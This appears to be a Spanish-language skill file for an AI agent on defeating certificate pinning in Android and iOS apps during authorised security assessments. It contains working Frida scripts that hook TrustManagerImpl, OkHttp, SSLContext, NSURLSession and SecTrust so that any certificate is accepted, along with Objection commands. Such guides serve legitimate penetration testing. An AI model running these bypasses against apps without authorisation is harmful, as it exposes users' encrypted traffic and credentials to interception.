---
name: realizacion-de-evasion-de-certificate-pinning-en-apps-moviles
description: 'Evade implementaciones de certificate pinning SSL/TLS en aplicaciones Android e iOS para habilitar la interceptación de tráfico durante evaluaciones de seguridad autorizadas. Cubre técnicas de evasión para OkHttp, TrustManager, NSURLSession y bibliotecas de terceros utilizando Frida, Objection y scripts personalizados. Se activa para solicitudes que involucran evasión de certificate pinning, omisión de SSL pinning, interceptación TLS móvil o pruebas de aplicaciones resistentes a proxy.

  '
domain: cybersecurity
subdomain: mobile-security
tags:
- seguridad-movil
- android
- ios
- certificate-pinning
- frida
- pruebas-de-penetracion
nist_csf:
- PR.PS-01
- PR.AA-05
- ID.RA-01
- DE.CM-09
mitre_attack:
- T1059
- T1056
- T1036
- T1078
- T1027
---
# Realización de evasión de certificate pinning en apps móviles

## Cuándo usar

Usa esta habilidad cuando:
- Una aplicación móvil rechace conexiones a través de un proxy debido a certificate pinning
- Se realicen pruebas de seguridad autorizadas que requieran interceptación de tráfico HTTPS
- Se evalúe la solidez y la dificultad de evasión de las implementaciones de pinning
- Se analice la defensa en profundidad de la seguridad de red de una aplicación móvil

**No usar** para evadir pinning en aplicaciones sin autorización explícita de pruebas.

## Requisitos previos

- Burp Suite configurado como proxy con escucha en todas las interfaces
- Dispositivo Android con root o dispositivo iOS con jailbreak
- Servidor Frida en ejecución en el dispositivo objetivo
- Objection instalado (`pip install objection`)
- Aplicación objetivo instalada y reproduciendo el comportamiento de pinning

## Flujo de trabajo

### Paso 1: Identificar la implementación de pinning

**Métodos de pinning en Android a identificar:**
```
1. Network Security Config (res/xml/network_security_config.xml)
   <pin-set> with certificate hash pins

2. OkHttp CertificatePinner
   CertificatePinner.Builder().add("api.target.com", "sha256/...")

3. Custom TrustManager
   X509TrustManager overrides in code

4. Third-party libraries
   - TrustKit
   - Certificate Transparency checks
```

**Métodos de pinning en iOS:**
```
1. NSURLSession delegate (URLSession:didReceiveChallenge:)
2. ATS (App Transport Security) with custom trust evaluation
3. TrustKit framework
4. Alamofire ServerTrustPolicy
5. Custom SecTrust evaluation
```

### Paso 2: Evadir con Objection (enfoque más rápido)

```bash
# Android
objection --gadget com.target.app explore
android sslpinning disable

# iOS
objection --gadget com.target.app explore
ios sslpinning disable
```

Objection intercepta (hook) implementaciones comunes de pinning, incluidas OkHttp `CertificatePinner`, `TrustManagerImpl`, métodos delegados de `NSURLSession` y la evaluación de `SecTrust`.

### Paso 3: Evadir con scripts personalizados de Frida

**Android - Evasión universal de SSL Pinning:**
```javascript
// android_ssl_bypass.js
Java.perform(function() {
    // Bypass TrustManagerImpl
    var TrustManagerImpl = Java.use("com.android.org.conscrypt.TrustManagerImpl");
    TrustManagerImpl.verifyChain.implementation = function(untrustedChain, trustAnchorChain,
        host, clientAuth, ocspData, tlsSctData) {
        console.log("[+] Bypassing TrustManagerImpl for: " + host);
        return untrustedChain;
    };

    // Bypass OkHttp3 CertificatePinner
    try {
        var CertificatePinner = Java.use("okhttp3.CertificatePinner");
        CertificatePinner.check.overload("java.lang.String", "java.util.List").implementation =
            function(hostname, peerCertificates) {
                console.log("[+] Bypassing OkHttp3 pinning for: " + hostname);
                return;
            };
    } catch(e) {}

    // Bypass custom X509TrustManager
    var X509TrustManager = Java.use("javax.net.ssl.X509TrustManager");
    var TrustManager = Java.registerClass({
        name: "com.bypass.TrustManager",
        implements: [X509TrustManager],
        methods: {
            checkClientTrusted: function(chain, authType) {},
            checkServerTrusted: function(chain, authType) {},
            getAcceptedIssuers: function() { return []; }
        }
    });

    // Bypass SSLContext
    var SSLContext = Java.use("javax.net.ssl.SSLContext");
    SSLContext.init.overload("[Ljavax.net.ssl.KeyManager;",
        "[Ljavax.net.ssl.TrustManager;", "java.security.SecureRandom").implementation =
        function(km, tm, sr) {
            console.log("[+] Replacing TrustManagers in SSLContext.init");
            this.init(km, [TrustManager.$new()], sr);
        };

    // Bypass NetworkSecurityConfig (Android 7+)
    try {
        var NetworkSecurityConfig = Java.use(
            "android.security.net.config.NetworkSecurityConfig");
        NetworkSecurityConfig.isCleartextTrafficPermitted.implementation = function() {
            return true;
        };
    } catch(e) {}

    console.log("[*] SSL pinning bypass loaded");
});
```

```bash
frida -U -f com.target.app -l android_ssl_bypass.js --no-pause
```

**iOS - Evasión universal de SSL Pinning:**
```javascript
// ios_ssl_bypass.js
if (ObjC.available) {
    // Bypass NSURLSession delegate
    var resolver = new ApiResolver("objc");
    resolver.enumerateMatches(
        "-[* URLSession:didReceiveChallenge:completionHandler:]", {
        onMatch: function(match) {
            Interceptor.attach(match.address, {
                onEnter: function(args) {
                    var completionHandler = new ObjC.Block(args[4]);
                    var NSURLSessionAuthChallengeUseCredential = 0;
                    var trust = new ObjC.Object(args[3])
                        .protectionSpace().serverTrust();
                    var credential = ObjC.classes.NSURLCredential
                        .credentialForTrust_(trust);
                    completionHandler.invoke(NSURLSessionAuthChallengeUseCredential,
                        credential);
                }
            });
        },
        onComplete: function() {}
    });

    // Bypass SecTrustEvaluate
    var SecTrustEvaluateWithError = Module.findExportByName(
        "Security", "SecTrustEvaluateWithError");
    if (SecTrustEvaluateWithError) {
        Interceptor.replace(SecTrustEvaluateWithError, new NativeCallback(
            function(trust, error) {
                return 1;  // Always return true
            }, "bool", ["pointer", "pointer"]
        ));
    }

    console.log("[*] iOS SSL pinning bypass loaded");
}
```

### Paso 4: Manejar pinning avanzado

Para aplicaciones que utilizan pinning avanzado (TrustKit, comprobaciones binarias personalizadas):

```bash
# Identify the specific pinning library
frida-trace -U -n TargetApp -m "*[*Trust*]" -m "*[*Pin*]" -m "*[*SSL*]" -m "*[*Certificate*]"

# Hook the identified validation function
# Custom Frida script targeting the specific implementation
```

### Paso 5: Verificar el éxito de la evasión

Después de aplicar la evasión:
1. Configura el proxy del dispositivo apuntando a Burp Suite
2. Abre la aplicación objetivo y navega por los flujos autenticados
3. Verifica que el tráfico HTTPS aparezca en el historial HTTP de Burp Suite
4. Comprueba si queda alguna conexión con pinning que no se esté capturando

## Conceptos clave

| Término | Definición |
|---------|------------|
| **Certificate Pinning** | Restringir los certificados de servidor aceptados a un conjunto conocido, evitando ataques MITM mediante CA no autorizadas |
| **Public Key Pinning** | Fijar el hash de la clave pública del servidor en lugar del certificado completo, permitiendo sobrevivir a la rotación de certificados |
| **Network Security Config** | Configuración XML de Android para declarar anclas de confianza, pines y políticas de texto plano por dominio |
| **TrustKit** | Biblioteca de código abierto que implementa certificate pinning con informes tanto para Android como para iOS |
| **Obsolescencia de HPKP** | El encabezado HTTP Public Key Pinning quedó obsoleto en navegadores, pero el concepto persiste en aplicaciones móviles |

## Herramientas y sistemas

- **Objection**: Evasión de pinning preconstruida para bibliotecas comunes (OkHttp, NSURLSession, TrustKit)
- **Frida**: Hooks personalizados en JavaScript dirigidos a implementaciones específicas de pinning
- **apktool**: Descompilación de APK para identificar pinning en Network Security Config
- **SSLUnpinning (Xposed)**: Módulo del marco Xposed para deshabilitar pinning en todo el sistema en Android
- **ssl-kill-switch2**: Tweak de iOS para deshabilitar SSL pinning a nivel de sistema en dispositivos con jailbreak

## Errores comunes

- **Certificate Transparency**: Algunas aplicaciones verifican registros CT además del pinning; puede ser necesario evadir la verificación CT por separado.
- **Pinning multicapa**: Las aplicaciones pueden implementar pinning en varios niveles (OkHttp + `TrustManager` personalizado). Evade todas las capas.
- **Pinning a nivel binario**: Algunas aplicaciones validan certificados en código nativo C/C++, lo que requiere usar `Interceptor.attach` en direcciones de funciones nativas en lugar de hooks en Java/ObjC.
- **Actualizaciones dinámicas de pinning**: Las aplicaciones que usan TrustKit o similares pueden descargar pines actualizados desde un servidor. Monitorea la rotación de pines durante las pruebas.